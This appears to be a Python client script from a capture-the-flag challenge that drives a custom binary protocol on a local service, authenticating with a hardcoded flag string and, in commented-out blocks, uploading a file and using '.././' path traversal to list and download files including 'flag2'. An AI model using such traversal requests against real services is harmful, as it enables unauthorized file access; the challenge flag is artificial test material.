import socket

HOST = "127.17.0.1"
PORT = 2505

#s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

password = "ASF{MucH_s4fE_s0_StR0nKk_w0W}"

with socket.create_connection((HOST, PORT), timeout=3000.0) as s:

    s.connect((HOST, PORT))
    
    #Handshake
    s.sendall(bytes([0x04,0xf0,0x0d,0xba,0xbe]))
    rep = s.recv(4096)
    print("Réponse du serveur:", rep)

    # Commande HELP
    payload = bytes([0x01,0x07,0x00,0x0c])+b""
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)

    # AUTHENTICATE
    data = password
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x05,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)
    
    
    """
    # REBOOT
    payload = bytes([0x01,0x06,0x00,0x00])
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)
    """

        
    """
    # UPLOAD
    with open("archive.zip", "rb") as f:
        zip_data = f.read()

    data = "archive.zip".encode("utf-8")+b"\x00"+zip_data
    nb_octets = len(data)
    payload = bytes([0x01,0x04])+nb_octets.to_bytes(2, "big")+data
    s.sendall(payload)
    
    rep = s.recv(4096)
    print("Réponse du serveur:", rep)
    
    # LS
    data = ".././."
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x02,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)
    

    # DOWNLOAD
    data = ".././notes.txt.rKNw0s"
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x03,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)

    # DOWNLOAD
    data = "flag2"
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x03,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)
    """